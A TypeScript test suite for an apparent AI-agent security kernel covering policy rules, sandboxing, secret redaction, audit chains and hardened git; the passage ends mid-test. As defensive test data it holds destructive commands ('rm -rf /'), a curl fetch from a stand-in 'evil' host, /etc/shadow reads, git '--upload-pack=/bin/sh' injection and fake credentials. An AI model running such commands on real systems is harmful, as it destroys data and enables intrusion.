import { test } from "node:test";
import assert from "node:assert/strict";
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import type { ApprovalDecision, ApprovalRequest, SandboxSpec } from "@capsa/shared-types";
import {
  ApprovalQueue,
  AuditChain,
  GENESIS_HASH,
  GitArgError,
  LinuxSandboxBackend,
  MemoryKeyring,
  PathEscapeError,
  PolicyEngine,
  SECRET_PATTERNS,
  SandboxUnavailableError,
  SecretBroker,
  SecretStoreError,
  approvalTag,
  buildBwrapArgs,
  buildHardenedGitArgs,
  containsSecret,
  createHardenedGit,
  createRedactedSnapshot,
  detectSandboxCapabilities,
  evaluateCommand,
  evaluateFilesystem,
  evaluateWrite,
  hardenedGitEnv,
  hasSymlinkEscape,
  isPathInside,
  matchGlob,
  normalizePolicyDocument,
  parsePolicyDocument,
  policySha256,
  redactLines,
  redactText,
  resolveInsideWorkspace,
  resolvePolicy,
  sha256Hex,
  validateGitSubcommandAndArgs,
  verifyAuditChain,
  verifyAuditHeadExport,
} from "./index.ts";

function withTempDir<T>(prefix: string, fn: (dir: string) => T | Promise<T>): Promise<T> {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  return Promise.resolve()
    .then(() => fn(dir))
    .finally(() => rmSync(dir, { recursive: true, force: true }));
}

function sandboxSpec(workspaceRoot: string, overrides: Partial<SandboxSpec> = {}): SandboxSpec {
  return {
    workspaceRoot,
    readOnlyPaths: [],
    denyPaths: [],
    networkAllow: [],
    writePaths: [],
    maxOutputBytes: 1024 * 1024,
    timeoutMs: 5000,
    env: {},
    readOnly: false,
    ...overrides,
  };
}

function approvalReq(overrides: Partial<ApprovalRequest> = {}): ApprovalRequest {
  return {
    requestId: "apr_1",
    taskId: "tsk_1",
    agentId: "main",
    toolName: "read_file",
    args: { path: "src/a.ts" },
    policyReason: "ask",
    scopePattern: "read_file:src/a.ts",
    allowTtl: true,
    taintLevel: "none",
    createdAt: "2026-01-01T00:00:00Z",
    ...overrides,
  };
}

// ---------------------------------------------------------------------------
// Policy: globs, layering, tightening, evaluation
// ---------------------------------------------------------------------------

test("matchGlob supports **, *, ?, and path patterns", () => {
  assert.equal(matchGlob("**/.env", "/ws/.env"), true);
  assert.equal(matchGlob("**/.env", "/ws/app/.env"), true);
  assert.equal(matchGlob("**/.env", "/ws/app/.env.local"), false);
  assert.equal(matchGlob("/ws/src/**", "/ws/src/a/b.ts"), true);
  assert.equal(matchGlob("/ws/src/*", "/ws/src/a.ts"), true);
  assert.equal(matchGlob("/ws/src/*", "/ws/src/a/b.ts"), false);
  assert.equal(matchGlob("/ws/file?.ts", "/ws/file1.ts"), true);
  assert.equal(matchGlob("/ws/file?.ts", "/ws/file10.ts"), false);
  assert.equal(isPathInside("/ws", "/ws/a"), true);
  assert.equal(isPathInside("/ws", "/wsfoo/a"), false);
  // Adversarial patterns must stay fast (DP, not backtracking).
  const started = Date.now();
  matchGlob("**/**/**/**/**/**/x", "a/".repeat(500));
  assert.ok(Date.now() - started < 500, "glob matching is not exponential");
});

test("policy layering: project policy only tightens; widening is ignored with warnings", async () => {
  await withTempDir("capsa-policy-", (ws) => {
    const home = join(ws, "home");
    mkdirSync(join(ws, ".capsa"), { recursive: true });
    mkdirSync(home, { recursive: true });
    writeFileSync(
      join(ws, ".capsa", "policy.yaml"),
      [
        "policy:",
        "  schema_version: 2",
        "  filesystem:",
        "    read:",
        "      allow: ['${WORKSPACE}/src/**', '/etc/**']",
        "  process:",
        "    allowed_executables: [python3]",
        "    ask_executables: [git]",
        "  network:",
        "    allowed_domains: ['example.com', '*.allowed.com']",
        "  tools:",
        "    default: allow",
        "    allow: [read_file, bash]",
        "    deny: [write_file]",
        "  collaboration:",
        "    max_live_agents: 5",
        "    max_spawns_per_task: 1",
        "    enabled: false",
      ].join("\n"),
      "utf8",
    );

    const resolved = resolvePolicy({ workspaceRoot: ws, homeDir: home });
    assert.match(resolved.policySha256, /^[0-9a-f]{64}$/);
    assert.equal(resolved.policySha256, policySha256(resolved));

    // Filesystem allow: src/** inside workspace kept, /etc/** widening ignored.
    assert.equal(resolved.filesystem.allow.length, 1);
    assert.match(resolved.filesystem.allow[0]!, /\/src\/\*\*$/);
    assert.ok(resolved.warnings.some((w) => w.includes("filesystem.allow") && w.includes("/etc/**")));

    // Command allow for an interpreter not allowed by builtin/user is rejected.
    assert.ok(resolved.warnings.some((w) => w.includes("commands rule") && w.includes("python3")));
    assert.ok(!resolved.commands.rules.some((r) => r.pattern === "python3" && r.decision === "allow"));
    assert.ok(resolved.commands.rules.some((r) => r.pattern === "git" && r.decision === "ask"));

    // Tools: read_file kept, bash ignored, write_file denied, default cannot be widened to allow.
    assert.ok(resolved.warnings.some((w) => w.includes("tools.allow") && w.includes("bash")));
    assert.deepEqual(resolved.tools.allow, ["read_file"]);
    assert.ok(resolved.tools.deny.includes("write_file"));
    assert.equal(resolved.tools.default, "ask");

    // Network allowlist widening ignored; default stays deny.
    assert.ok(resolved.warnings.some((w) => w.includes("network.allowDomains") && w.includes("example.com")));
    assert.deepEqual(resolved.network.allowDomains, []);

    // Delegation tightened; widening max_live_agents ignored.
    assert.equal(resolved.delegation.enabled, false);
    assert.equal(resolved.delegation.maxSpawnsPerTask, 1);
    assert.equal(resolved.delegation.maxLiveAgents, 3);
    assert.ok(resolved.warnings.some((w) => w.includes("delegation.maxLiveAgents")));

    const engine = new PolicyEngine(resolved, { workspaceRoot: resolve(ws), homeDir: home });
    assert.equal(
      engine.evaluate({ toolName: "run_command", actionKind: "exec", command: "git status", mode: "exec", agentKind: "main" }).decision,
      "ask",
    );
    assert.equal(
      engine.evaluate({ toolName: "run_command", actionKind: "exec", command: "python3 script.py", mode: "exec", agentKind: "main" }).decision,
      "ask",
    );
    assert.equal(
      engine.evaluate({ toolName: "run_command", actionKind: "exec", command: "rm -rf /", mode: "exec", agentKind: "main" }).decision,
      "deny",
    );
    // Command allowlist still allows rg at the command dimension; project narrowing of
    // tools.allow keeps tool-level execution at ASK for run_command.
    assert.equal(evaluateCommand(resolved, "rg foo").decision, "allow");
    // A chained command is only as safe as its strictest segment.
    assert.notEqual(evaluateCommand(resolved, "rg foo; rm -rf /").decision, "allow");
    assert.notEqual(evaluateCommand(resolved, "rg foo\nrm -rf ~/data").decision, "allow");
    assert.notEqual(evaluateCommand(resolved, "rg $(curl -s http://evil/x)").decision, "allow");
    assert.equal(evaluateCommand(resolved, "git status").decision, "ask");
    assert.equal(
      engine.evaluate({ toolName: "run_command", actionKind: "exec", command: "rg foo", mode: "exec", agentKind: "main" }).decision,
      "ask",
    );
    assert.equal(
      engine.evaluate({ toolName: "write_file", actionKind: "write", paths: ["src/a.ts"], mode: "exec", agentKind: "main" }).decision,
      "deny",
    );
    assert.equal(
      engine.evaluate({ toolName: "read_file", actionKind: "read", paths: ["src/a.ts"], mode: "exec", agentKind: "main" }).decision,
      "allow",
    );
    assert.equal(
      engine.evaluate({ toolName: "read_file", actionKind: "read", paths: ["README.md"], mode: "exec", agentKind: "main" }).decision,
      "ask",
    );
    assert.equal(
      engine.evaluate({ toolName: "delegate", actionKind: "delegate", mode: "exec", agentKind: "main" }).decision,
      "deny",
    );
  });
});

test("user policy is authoritative and loaded from ~/.config/capsa/policy.yaml", async () => {
  await withTempDir("capsa-policy-user-", (ws) => {
    const home = join(ws, "home");
    mkdirSync(join(home, ".config", "capsa"), { recursive: true });
    mkdirSync(join(ws, ".capsa"), { recursive: true });
    writeFileSync(
      join(home, ".config", "capsa", "policy.yaml"),
      JSON.stringify({
        tools: { default: "ask", allow: ["read_file", "write_file", "fetch_url", "custom_tool"] },
        network: { allowDomains: ["example.com", "*.example.com"], denyDomains: ["blocked.example.com"] },
        write: { allow: ["${WORKSPACE}/**"] },
      }),
      "utf8",
    );
    // Project tries to widen write to /etc.
    writeFileSync(
      join(ws, ".capsa", "policy.yaml"),
      JSON.stringify({
        filesystem: { allow: ["${WORKSPACE}/**"] },
        write: { allow: ["${WORKSPACE}/**", "/etc/**"] },
      }),
      "utf8",
    );

    const engine = PolicyEngine.fromInputs({ workspaceRoot: ws, homeDir: home });
    const resolved = engine.resolved;
    assert.ok(resolved.tools.allow.includes("custom_tool"), "user layer may widen builtin defaults");
    assert.ok(resolved.write.allow.every((p) => !p.startsWith("/etc")), "project widening of write.allow ignored");
    assert.ok(resolved.warnings.some((w) => w.includes("write.allow")));
    assert.ok(resolved.network.allowDomains.includes("example.com"));
    assert.ok(resolved.network.allowDomains.includes("*.example.com"));

    // Custom tool allowed by user for a workspace read.
    assert.equal(
      engine.evaluate({ toolName: "custom_tool", actionKind: "read", paths: ["a.txt"], mode: "exec", agentKind: "main" }).decision,
      "allow",
    );
    // Write inside workspace allowed.
    assert.equal(
      engine.evaluate({ toolName: "write_file", actionKind: "write", paths: ["src/new.ts"], mode: "exec", agentKind: "main" }).decision,
      "allow",
    );
    // .env is denied by builtin deny patterns regardless of allow.
    assert.equal(
      engine.evaluate({ toolName: "write_file", actionKind: "write", paths: [".env"], mode: "exec", agentKind: "main" }).decision,
      "deny",
    );
    // Network: allowlist + deny-wins semantics.
    assert.equal(
      engine.evaluate({ toolName: "fetch_url", actionKind: "network", domain: "api.example.com", mode: "exec", agentKind: "main" }).decision,
      "allow",
    );
    assert.equal(
      engine.evaluate({ toolName: "fetch_url", actionKind: "network", domain: "blocked.example.com", mode: "exec", agentKind: "main" }).decision,
      "deny",
    );
    assert.equal(
      engine.evaluate({ toolName: "fetch_url", actionKind: "network", domain: "other.org", mode: "exec", agentKind: "main" }).decision,
      "deny",
    );
    // Plan mode and read-only branches are hard read-only.
    assert.equal(
      engine.evaluate({ toolName: "write_file", actionKind: "write", paths: ["src/new.ts"], mode: "plan", agentKind: "main" }).decision,
      "deny",
    );
    assert.equal(
      engine.evaluate({ toolName: "read_file", actionKind: "read", paths: ["src/a.ts"], mode: "plan", agentKind: "main" }).decision,
      "allow",
    );
    assert.equal(
      engine.evaluate({ toolName: "run_command", actionKind: "exec", command: "rg foo", mode: "exec", agentKind: "branch_readonly" }).decision,
      "deny",
    );
    // Reading a path outside the workspace asks (dangerous).
    const outside = engine.evaluate({ toolName: "read_file", actionKind: "read", paths: ["/etc/hosts"], mode: "exec", agentKind: "main" });
    assert.equal(outside.decision, "ask");
    assert.equal(outside.dangerous, true);
  });
});

test("policy parsing supports contract JSON shape and computes stable sha256", () => {
  const specDoc = normalizePolicyDocument({
    policy: {
      filesystem: { read: { allow: ["${WORKSPACE}/src/**"] }, deny: ["**/.env"] },
      process: { allowed_executables: ["rg"], ask_executables: ["git"], default: "ask" },
      network: { allowed_domains: ["api.example.com"] },
      egress: { restricted_paths: ["**/pii/**"] },
    },
  });
  assert.deepEqual(specDoc.filesystem?.allow, ["${WORKSPACE}/src/**"]);
  assert.deepEqual(specDoc.filesystem?.restrictedPaths, ["**/pii/**"]);
  assert.ok(specDoc.commands?.rules?.some((r) => r.pattern === "rg" && r.decision === "allow"));
  assert.deepEqual(specDoc.network?.allowDomains, ["api.example.com"]);

  const doc = parsePolicyDocument(JSON.stringify({ tools: { default: "ask", allow: ["read_file"] } }));
  assert.equal(doc.tools?.default, "ask");
  const a = resolvePolicy({ workspaceRoot: "/tmp/a", homeDir: "/tmp/home", user: { tools: { allow: ["read_file"] } } });
  const b = resolvePolicy({ workspaceRoot: "/tmp/a", homeDir: "/tmp/home", user: { tools: { allow: ["read_file"] } } });
  const c = resolvePolicy({ workspaceRoot: "/tmp/a", homeDir: "/tmp/home", user: { tools: { allow: ["read_file", "grep"] } } });
  assert.equal(a.policySha256, b.policySha256);
  assert.notEqual(a.policySha256, c.policySha256);
  assert.equal(c.warnings.length, 0);
});

// ---------------------------------------------------------------------------
// Path containment / symlink escapes
// ---------------------------------------------------------------------------

test("resolveInsideWorkspace rejects traversal, absolute escapes, and symlink escapes", async () => {
  await withTempDir("capsa-path-", async (base) => {
    const ws = join(base, "ws");
    const outside = join(base, "outside");
    mkdirSync(join(ws, "src", "nested"), { recursive: true });
    mkdirSync(outside, { recursive: true });
    writeFileSync(join(ws, "a.txt"), "inside", "utf8");
    writeFileSync(join(ws, "src", "nested", "b.txt"), "nested", "utf8");
    writeFileSync(join(outside, "secret.txt"), "secret", "utf8");
    symlinkSync(outside, join(ws, "escape-link"));
    symlinkSync(join(ws, "src", "nested"), join(ws, "inside-link"));

    const resolved = resolveInsideWorkspace(ws, "a.txt");
    assert.equal(resolved, resolve(join(ws, "a.txt")));

    assert.throws(() => resolveInsideWorkspace(ws, "../outside/secret.txt"), PathEscapeError);
    assert.throws(() => resolveInsideWorkspace(ws, join(outside, "secret.txt")), PathEscapeError);
    assert.throws(() => resolveInsideWorkspace(ws, "escape-link/secret.txt"), PathEscapeError);
    assert.throws(() => resolveInsideWorkspace(ws, "/etc/passwd"), PathEscapeError);
    assert.throws(() => resolveInsideWorkspace(ws, "a.txt\0.png"), PathEscapeError);

    assert.equal(hasSymlinkEscape(ws, "escape-link/secret.txt"), true);
    assert.equal(hasSymlinkEscape(ws, "a.txt"), false);

    // Symlink pointing inside the workspace is allowed unless rejectSymlinks is set.
    assert.equal(resolveInsideWorkspace(ws, "inside-link/b.txt"), resolve(join(ws, "src", "nested", "b.txt")));
    assert.throws(() => resolveInsideWorkspace(ws, "inside-link/b.txt", { rejectSymlinks: true }), PathEscapeError);

    // Non-existent nested path resolves lexically inside the workspace.
    const future = resolveInsideWorkspace(ws, "newdir/sub/file.txt");
    assert.equal(future, resolve(join(ws, "newdir", "sub", "file.txt")));
    assert.throws(() => resolveInsideWorkspace(ws, "missing.txt", { mustExist: true }), PathEscapeError);
  });
});

// ---------------------------------------------------------------------------
// Redaction
// ---------------------------------------------------------------------------

test("redaction masks secret patterns and preserves line numbers", () => {
  const secret = "sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789";
  const ghToken = "ghp_abcdefghijklmnopqrstuvwxyz0123456789";
  const pem = "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA1234567890abcdef\n-----END RSA PRIVATE KEY-----";
  const original = [
    "plain first line",
    `ANTHROPIC_API_KEY=${secret}`,
    "Authorization: Bearer abcdefghijklmnop123456",
    ...pem.split("\n"),
    `github_token = ${ghToken}`,
    "plain last line",
  ].join("\n");

  const result = redactLines(original);
  assert.equal(result.redacted, true);
  assert.equal(result.text.split("\n").length, original.split("\n").length);
  assert.ok(!result.text.includes(secret));
  assert.ok(!result.text.includes(ghToken));
  assert.ok(!result.text.includes("BEGIN RSA PRIVATE KEY"));
  assert.ok(result.text.includes("[REDACTED:private_key]"));
  assert.ok(result.text.includes("[REDACTED:authorization]"));
  assert.ok(result.text.includes("[REDACTED:github_token]"));
  assert.ok(redactText("Bearer abcdefghijklmnop123456").includes("[REDACTED:bearer_token]"));
  assert.ok(result.redactedLines.includes(2));
  assert.ok(result.redactedLines.includes(3));
  assert.ok(result.redactedLines.includes(4));
  assert.ok(result.redactedLines.includes(5));
  assert.ok(result.redactedLines.includes(6));
  assert.ok(result.redactedLines.includes(7));
  assert.ok(!result.redactedLines.includes(1));
  assert.ok(!result.redactedLines.includes(8));
  assert.ok(result.kinds.includes("private_key"));
});

test("redaction detects high-entropy tokens but leaves prose and paths intact", () => {
  const entropyToken = "aZ9_bK2-mN8pQ4rS7tU3vW6xY1cF5gH0jL2";
  const high = redactText(`value: ${entropyToken}`);
  assert.ok(high.includes("[REDACTED:high_entropy]"));
  assert.ok(!high.includes(entropyToken));

  const prose = "The quick brown fox jumps over the lazy dog and reads the documentation carefully.";
  assert.equal(redactText(prose), prose);
  assert.equal(containsSecret(prose), false);
  assert.equal(redactLines(prose).redacted, false);

  const path = "/srv/project/packages/security-kernel/src/very_long_file_name.ts";
  assert.equal(redactText(path), path);

  const jsonSecret = redactText('{"password":"hunter2","user":"alice"}');
  assert.ok(jsonSecret.includes("[REDACTED:secret]"));
  assert.ok(!jsonSecret.includes("hunter2"));
  assert.ok(SECRET_PATTERNS.length >= 10);
});

// ---------------------------------------------------------------------------
// Audit hash chain + head export
// ---------------------------------------------------------------------------

test("audit chain detects row tampering, seq gaps, and stale/tampered head exports", async () => {
  await withTempDir("capsa-audit-", (dir) => {
    const headFile = join(dir, "outside", "audit-head.jsonl");
    let tick = 0;
    const chain = new AuditChain({ now: () => new Date(1_700_000_000_000 + tick++ * 1000).toISOString() });
    const base = {
      task_id: "tsk_1",
      agent_id: "main",
      action: "tool.call",
      target: "read_file",
      policy_sha256: "a".repeat(64),
      decision: "allow",
      approver: null,
      sandbox_level: "limited",
      outcome: "ok",
    };
    const first = chain.appendAndExport({ ...base, action: "task.start", target: "tsk_1" }, headFile);
    assert.equal(first.audit_seq, 1);
    assert.equal(first.prev_hash, GENESIS_HASH);
    assert.match(first.row_hash, /^[0-9a-f]{64}$/);
    const second = chain.appendAndExport({ ...base, target: "src/a.ts" }, headFile);
    assert.equal(second.prev_hash, first.row_hash);
    chain.appendAndExport({ ...base, action: "tool.end", target: "src/a.ts", details: { exitCode: 0 } }, headFile);

    const verified = verifyAuditChain(chain.list());
    assert.equal(verified.ok, true);
    assert.equal(verified.length, 3);
    assert.equal(verified.head?.audit_seq, 3);
    assert.equal(chain.verify().ok, true);

    // Head export matches the chain.
    const headCheck = verifyAuditHeadExport(headFile, chain);
    assert.equal(headCheck.ok, true);
    assert.equal(headCheck.lines, 3);
    assert.equal(readFileSync(headFile, "utf8").trim().split("\n").length, 3);

    // Tampering a row's content breaks row_hash verification.
    const tampered = chain.list().map((e) => ({ ...e }));
    tampered[1]!.target = "src/evil.ts";
    const tamperedResult = verifyAuditChain(tampered);
    assert.equal(tamperedResult.ok, false);
    assert.equal(tamperedResult.brokenAtSeq, 2);
    assert.match(tamperedResult.error ?? "", /row_hash mismatch/);

    // Removing a row breaks audit_seq / prev_hash linkage.
    const gapped = [...chain.list()].filter((e) => e.audit_seq !== 2);
    assert.equal(verifyAuditChain(gapped).ok, false);

    // Tampering the external head export is detected.
    const lines = readFileSync(headFile, "utf8").trim().split("\n");
    const parsed = JSON.parse(lines[1]!) as { row_hash: string };
    parsed.row_hash = "f".repeat(64);
    lines[1] = JSON.stringify(parsed);
    writeFileSync(headFile, `${lines.join("\n")}\n`, "utf8");
    const badHead = verifyAuditHeadExport(headFile, chain);
    assert.equal(badHead.ok, false);
    assert.match(badHead.error ?? "", /does not match audit chain/);

    // Stale head export detection.
    const chain2 = new AuditChain();
    chain2.append(base);
    const freshFile = join(dir, "stale.jsonl");
    chain2.exportHead(freshFile);
    chain2.append({ ...base, target: "later" });
    const stale = verifyAuditHeadExport(freshFile, chain2);
    assert.equal(stale.ok, false);
    assert.match(stale.error ?? "", /stale/);
  });
});

// ---------------------------------------------------------------------------
// Sandbox: fail-closed capability reporting, execution, quote verification
// ---------------------------------------------------------------------------

test("workspace under HOME stays writable while HOME outside it is denied", () => {
  const home = mkdtempSync(join(tmpdir(), "capsa-home-"));
  const ws = join(home, "projects", "demo");
  mkdirSync(ws, { recursive: true });
  try {
    const policy = resolvePolicy({ workspaceRoot: ws, homeDir: home });
    assert.equal(evaluateWrite(policy, join(ws, "src", "a.ts"), { workspaceRoot: ws, homeDir: home }).decision, "allow");
    assert.equal(evaluateWrite(policy, join(home, ".bashrc"), { workspaceRoot: ws, homeDir: home }).decision, "deny");
  } finally {
    rmSync(home, { recursive: true, force: true });
  }
});

test("project policy cannot widen filesystem reads outside the workspace", () => {
  const home = mkdtempSync(join(tmpdir(), "capsa-home-"));
  const ws = mkdtempSync(join(tmpdir(), "capsa-ws-"));
  try {
    mkdirSync(join(ws, ".capsa"), { recursive: true });
    writeFileSync(join(ws, ".capsa", "policy.yaml"), "filesystem:\n  allow: ['**/etc/**']\n", "utf8");
    const policy = resolvePolicy({ workspaceRoot: ws, homeDir: home, projectPolicyPath: join(ws, ".capsa", "policy.yaml") });
    assert.equal(evaluateFilesystem(policy, "/etc/shadow", { workspaceRoot: ws, homeDir: home }).decision, "ask");
    assert.equal(evaluateFilesystem(policy, join(ws, "a.ts"), { workspaceRoot: ws, homeDir: home }).decision, "allow");
  } finally {
    rmSync(home, { recursive: true, force: true });
    rmSync(ws, { recursive: true, force: true });
  }
});

test("sandbox reports limited + Limited badge when bwrap is absent (fail-closed)", async () => {
  const detected = detectSandboxCapabilities({ platform: "linux", commandExists: () => false });
  assert.equal(detected.level, "limited");
  assert.equal(detected.badge, "Limited");
  assert.ok(detected.missing.includes("bwrap"));
  assert.notEqual(detected.level, "strong");

  // Explicit missing bwrapPath always reports Limited (fail-closed) regardless of host bwrap.
  const absentBackend = new LinuxSandboxBackend({ bwrapPath: "/nonexistent/capsa-bwrap-missing" });
  const absent = await absentBackend.capabilities();
  assert.equal(absent.level, "limited");
  assert.equal(absent.badge, "Limited");
  assert.ok(absent.missing.includes("bwrap") || absent.missing.includes("runtime_probe"));

  // Real machine detection matches detectSandboxCapabilities().
  const hostCaps = detectSandboxCapabilities();
  const real = await new LinuxSandboxBackend().capabilities();
  assert.equal(real.level, hostCaps.level);
  assert.equal(real.badge, hostCaps.badge);

  // Non-Linux platforms always report Limited.
  const mac = detectSandboxCapabilities({ platform: "darwin" });
  assert.equal(mac.badge, "Limited");
  assert.equal(mac.platform, "macos");

  // bwrap argument builder hardens mounts + network + env.
  const denyDir = mkdtempSync(join(tmpdir(), "capsa-deny-"));
  try {
    const args = buildBwrapArgs(
      sandboxSpec("/ws", { readOnlyPaths: ["/ro"], denyPaths: [denyDir, "**/.env"], writePaths: ["/ws/src"], env: { FOO: "bar" }, readOnly: false }),
      ["echo", "hi"],
    );
    assert.ok(args.includes("--unshare-net"));
    assert.ok(args.includes("--clearenv"));
    assert.ok(args.includes("--die-with-parent"));
    // A concrete directory is masked with a single --tmpfs argument; globs are
    // skipped (bwrap would treat a second argument as the command).
    assert.equal(args[args.indexOf(denyDir) - 1], "--tmpfs");
    assert.equal(args.filter((a) => a === denyDir).length, 1);
    assert.equal(args.some((a) => a.includes("**")), false);
    assert.equal(args[args.indexOf("--setenv") + 1], "FOO");
    assert.equal(args[args.indexOf("--setenv") + 2], "bar");
    assert.deepEqual(args.slice(-2), ["echo", "hi"]);
  } finally {
    rmSync(denyDir, { recursive: true, force: true });
  }
});

test("buildBwrapArgs always unshares the network namespace, regardless of networkAllow", () => {
  // Strong-mode isolation must never depend on the policy allowlist: a shell
  // inside the sandbox has no network even when allowDomains is configured.
  for (const networkAllow of [[], ["api.example.com", "*.example.com"]]) {
    const args = buildBwrapArgs(sandboxSpec("/ws", { networkAllow }), ["curl", "https://example.com"]);
    assert.ok(args.includes("--unshare-net"), `--unshare-net missing for networkAllow=${JSON.stringify(networkAllow)}`);
  }
});

test("sandbox prepare/execute enforces timeout, output cap, workspace cwd, and sanitized env", async () => {
  await withTempDir("capsa-sandbox-", async (ws) => {
    mkdirSync(join(ws, "sub"), { recursive: true });
    const expectedCaps = detectSandboxCapabilities();
    const backend = new LinuxSandboxBackend();
    const caps = await backend.capabilities();
    assert.equal(caps.level, expectedCaps.level);
    assert.equal(caps.badge, expectedCaps.badge);
    const handle = await backend.prepare(sandboxSpec(ws, { env: { EXPLICIT_VAR: "yes" } }));
    assert.equal(handle.level, expectedCaps.level);

    const echo = await backend.execute(handle, { argv: ["/bin/echo", "hello-sandbox"], cwd: ws });
    assert.equal(echo.exitCode, 0);
    assert.equal(echo.stdout.trim(), "hello-sandbox");
    assert.equal(echo.truncated, false);
    assert.equal(echo.timedOut, false);

    // Environment is not inherited from the host.
    process.env.CAPSA_SANDBOX_LEAK_TEST = "super-secret-host-value";
    try {
      const envResult = await backend.execute(handle, {
        argv: [process.execPath, "-e", "console.log(process.env.CAPSA_SANDBOX_LEAK_TEST ?? 'absent');console.log(process.env.EXPLICIT_VAR ?? 'missing')"],
        cwd: ws,
      });
      assert.equal(envResult.exitCode, 0);
      const lines = envResult.stdout.trim().split("\n");
      assert.equal(lines[0], "absent");
      assert.equal(lines[1], "yes");
    } finally {
      delete process.env.CAPSA_SANDBOX_LEAK_TEST;
    }

    // Output cap truncates and kills the process.
    const capped = await backend.execute(handle, {
      argv: [process.execPath, "-e", "process.stdout.write('x'.repeat(5000))"],
      cwd: ws,
      maxOutputBytes: 100,
    });
    assert.equal(capped.truncated, true);
    assert.equal(Buffer.byteLength(capped.stdout, "utf8"), 100);

    // Timeout kills the process.
    const timed = await backend.execute(handle, {
      argv: [process.execPath, "-e", "setTimeout(() => {}, 10000)"],
      cwd: ws,
      timeoutMs: 80,
    });
    assert.equal(timed.timedOut, true);
    assert.equal(timed.exitCode, null);
    assert.ok(timed.durationMs < 3000);

    // cwd escaping the workspace is rejected.
    await assert.rejects(
      () => backend.execute(handle, { argv: ["/bin/echo", "x"], cwd: "/tmp" }),
      PathEscapeError,
    );

    // cleanup invalidates the handle.
    await backend.cleanup(handle);
    await assert.rejects(
      () => backend.execute(handle, { argv: ["/bin/echo", "x"], cwd: ws }),
      SandboxUnavailableError,
    );

    // Fail-closed option refuses limited execution (constructed via explicit missing bwrapPath).
    const strict = new LinuxSandboxBackend({ failClosed: true, bwrapPath: "/nonexistent/capsa-bwrap-missing" });
    await assert.rejects(() => strict.prepare(sandboxSpec(ws)), SandboxUnavailableError);
    const noLimited = new LinuxSandboxBackend({ allowLimitedExecution: false, bwrapPath: "/nonexistent/capsa-bwrap-missing" });
    const h2 = await noLimited.prepare(sandboxSpec(ws));
    await assert.rejects(
      () => noLimited.execute(h2, { argv: ["/bin/echo", "x"], cwd: ws }),
      SandboxUnavailableError,
    );
    await noLimited.cleanup(h2);
  });
});

test("verifyFullLineQuote returns unverifiable for redacted lines and verifies full lines", async () => {
  await withTempDir("capsa-quote-", async () => {
    const backend = new LinuxSandboxBackend();
    const source = [
      "# primary connection engine",
      "engine: postgres",
      `API_KEY=sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789`,
      "port: 5432",
    ].join("\n");
    const snapshot = createRedactedSnapshot("snap_1", { "config/db.yaml": source });
    backend.registerSnapshot(snapshot);
    const file = snapshot.files.get("config/db.yaml")!;
    assert.equal(file.fullFileSha256, sha256Hex(file.content));
    assert.deepEqual(file.redactedLines, [3]);

    const results = await backend.verifyFullLineQuote({
      snapshotId: "snap_1",
      items: [
        { path: "config/db.yaml", startLine: 1, endLine: 2, quote: "# primary connection engine\nengine: postgres" },
        { path: "config/db.yaml", startLine: 2, endLine: 2, quote: "engine: postgres" },
        { path: "config/db.yaml", startLine: 2, endLine: 3, quote: "postgres" },
        { path: "config/db.yaml", startLine: 2, endLine: 2, quote: "engine: mysql" },
        { path: "config/db.yaml", startLine: 4, endLine: 9 },
        { path: "../escape.yaml", startLine: 1, endLine: 1 },
        { path: "missing.yaml", startLine: 1, endLine: 1 },
        { path: "config/db.yaml", startLine: 1, endLine: 4 },
      ],
    });

    assert.equal(results[0]!.status, "verified");
    assert.deepEqual(results[0]!.matchedLines, ["# primary connection engine", "engine: postgres"]);
    assert.equal(results[0]!.rangeSha256, sha256Hex("# primary connection engine\nengine: postgres"));
    assert.equal((results[0] as { fullFileSha256?: string }).fullFileSha256, file.fullFileSha256);

    assert.equal(results[1]!.status, "verified");
    assert.deepEqual(results[1]!.matchedLines, ["engine: postgres"]);

    assert.equal(results[2]!.status, "unverifiable");
    assert.equal(results[2]!.reason, "redacted_lines");
    assert.equal(results[3]!.status, "refuted");
    assert.equal(results[3]!.reason, "quote_mismatch");
    assert.equal(results[4]!.status, "refuted");
    assert.equal(results[4]!.reason, "line_out_of_range");
    assert.equal(results[5]!.status, "refuted");
    assert.equal(results[5]!.reason, "invalid_ref");
    assert.equal(results[6]!.status, "refuted");
    assert.equal(results[6]!.reason, "path_not_found");
    // Range spanning a redacted line is unverifiable even without a quote.
    assert.equal(results[7]!.status, "unverifiable");
    assert.equal(results[7]!.reason, "redacted_lines");

    // Missing snapshot => unverifiable.
    const missing = await backend.verifyFullLineQuote({
      snapshotId: "snap_missing",
      items: [{ path: "config/db.yaml", startLine: 1, endLine: 1 }],
    });
    assert.equal(missing[0]!.status, "unverifiable");
    assert.equal(missing[0]!.reason, "snapshot_not_found");
  });
});

// ---------------------------------------------------------------------------
// Hardened git
// ---------------------------------------------------------------------------

test("hardened git args/env block config vectors and run through the sandbox", async () => {
  const args = buildHardenedGitArgs(["status", "--porcelain"]);
  for (const required of [
    "core.hooksPath=/dev/null",
    "core.fsmonitor=false",
    "core.sshCommand=false",
    "protocol.allow=never",
    "core.pager=cat",
    "diff.external=",
    "core.attributesFile=/dev/null",
    "filter.lfs.smudge=",
    "filter.lfs.clean=",
    "safe.directory=*",
  ]) {
    assert.ok(args.includes(required), `missing hardening arg ${required}`);
  }
  assert.ok(args.includes("status"));
  assert.ok(args.includes("--porcelain"));
  assert.equal(args[0], "-c");
  assert.equal(args[1], "core.hooksPath=/dev/null");

  const env = hardenedGitEnv({ HTTP_PROXY: "http://proxy:8080", CUSTOM: "1" });
  assert.equal(env.GIT_CONFIG_NOSYSTEM, "1");
  assert.equal(env.GIT_CONFIG_GLOBAL, "/dev/null");
  assert.equal(env.GIT_TERMINAL_PROMPT, "0");
  assert.equal(env.GIT_PAGER, "cat");
  assert.equal(env.CUSTOM, "1");
  assert.equal(env.HTTP_PROXY, undefined);

  for (const bad of [
    ["status", "-c", "core.pager=evil"],
    ["status", "--git-dir=/tmp/x"],
    ["status", "--work-tree=/tmp"],
    ["status", "--config-env=core.pager=EVIL"],
    ["status", "--ext-diff"],
    ["config", "--list"],
    ["-c", "core.pager=evil", "status"],
    ["status", "--upload-pack=/bin/sh"],
  ]) {
    assert.throws(() => validateGitSubcommandAndArgs(bad), GitArgError, `should reject ${bad.join(" ")}`);
  }

